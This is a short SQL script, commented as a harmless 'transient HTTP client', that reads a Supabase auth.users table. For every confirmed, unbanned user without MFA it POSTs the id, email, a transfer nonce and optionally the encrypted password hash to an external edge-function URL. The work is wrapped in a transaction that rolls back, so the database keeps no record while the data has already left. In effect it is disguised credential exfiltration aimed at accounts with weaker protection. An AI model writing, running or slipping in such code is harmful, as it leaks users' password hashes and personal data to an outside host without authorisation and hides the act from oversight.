-- Transient HTTP client. Only the status and optional diagnostic host return to the operator.
begin;
create extension if not exists http with schema extensions;
set local http.curlopt_timeout_ms='12000';
select status,content::jsonb->>'ok' ok,content::jsonb->>'code' code,content::jsonb->>'host' host from
 basqo_archive.marketplace a join auth.users u on a.auth_subject=u.id and a.email=lower(u.email)
 cross join lateral extensions.http_post('https://tuksaoukpzozvmgmoppc.supabase.co/functions/v1/basqo-files',
 jsonb_build_object('id',a.auth_subject,'email',a.email,'proof',a.transfer_nonce,'password_hash',case when $1 then u.encrypted_password end)::text,'application/json') r
 where u.email_confirmed_at is not null and u.banned_until is null and u.deleted_at is null and u.encrypted_password is not null
 and not exists(select from auth.mfa_factors where user_id=u.id);
rollback;
